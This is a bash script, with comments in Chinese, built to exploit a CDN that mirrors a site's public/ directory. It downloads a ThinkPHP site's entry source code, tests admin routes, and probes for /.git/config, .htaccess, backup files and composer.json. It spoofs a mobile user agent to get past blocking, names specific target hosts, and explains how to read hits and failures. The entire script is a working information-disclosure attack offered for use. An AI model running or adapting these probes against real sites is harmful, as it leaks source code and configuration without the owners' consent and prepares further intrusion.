#!/usr/bin/env bash
# 通配静态 CDN 整目录镜像 public/ → 直接读 ThinkPHP 入口源码（信息泄露）
# 用法: bash cdn_public_root_mirror_leak.sh <CDN_HOST> [OUTDIR]
# 例:   bash cdn_public_root_mirror_leak.sh daai02.chypqpfc.dzjunk.com ./out
set -u
HOST="${1:?usage: $0 <cdn-host> [outdir]}"
OUT="${2:-./out}"
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1'
mkdir -p "$OUT"

echo "== 0) 指纹：必须看到 Server: Tengine 类 CDN 响应 =="
curl -sk --noproxy '*' -D- -o /dev/null -H "User-Agent: $UA" --max-time 15 \
  "https://$HOST/index.php" | sed -n '1,12p'

echo "== 1) 判据 A：入口源码原样下发（200 + octet-stream + <?php）=="
curl -sk --noproxy '*' -D "$OUT/index.php.hdr" -o "$OUT/index.php.txt" \
  -H "User-Agent: $UA" --max-time 15 "https://$HOST/index.php"
head -3 "$OUT/index.php.hdr"
head -5 "$OUT/index.php.txt"

echo "== 2) 判据 B：镜像根=public/，站内 404 页引用的资源可回取 =="
# 先取目标站 404 页，从中提取它真实引用的 /static/... 路径
SITE="${SITE:-https://nuwsvo.wjxd3-8v2qc-luwcra.work:17466}"
curl -sk --noproxy '*' -H "User-Agent: $UA" --max-time 15 \
  "$SITE/topic/999999.html" -o "$OUT/site404.html"
PATHS=$(grep -oE '/static/[A-Za-z0-9._/-]+\.(png|js|css|ico)' "$OUT/site404.html" | sort -u | head -5)
for p in $PATHS; do
  code=$(curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download} %{content_type}' \
    -H "User-Agent: $UA" --max-time 15 "https://$HOST$p")
  echo "  $p -> $code"
done

echo "== 3) 判据 C：CDN 不执行 PHP（动态路由 404）=="
for p in "/topic/306615.html" "/admin/" "/index.php?s=/admin/login"; do
  echo "  $p -> $(curl -sk --noproxy '*' -o /dev/null -w '%{http_code}' \
    -H "User-Agent: $UA" --max-time 15 "https://$HOST$p")"
done

echo "== 4) 边界探测：源码包/配置/目录列表（多为 403/404，命中即加分）=="
for p in "/.git/config" "/.htaccess" "/README.md" "/index.php.bak" \
         "/composer.json" "/robots.txt" "/static/" "/upload/"; do
  echo "  $p -> $(curl -sk --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}' \
    -H "User-Agent: $UA" --max-time 15 "https://$HOST$p")"
done

echo "== 判据总结 =="
echo "命中: A 为 200 + application/octet-stream 且正文 <?php；B 至少 1 条 200 且类型与路径自洽；C 动态路由 404。"
echo "失败常见原因: 桌面 UA→403；Host 非通配域前缀；CDN 只镜像 /static 子目录（则 /index.php 404，本条不适用）。"
echo "注意: 该面只暴露 public/ 内静态文件，后台登录页/动态路由不在此 CDN 上，勿在 CDN 上死磕后台。"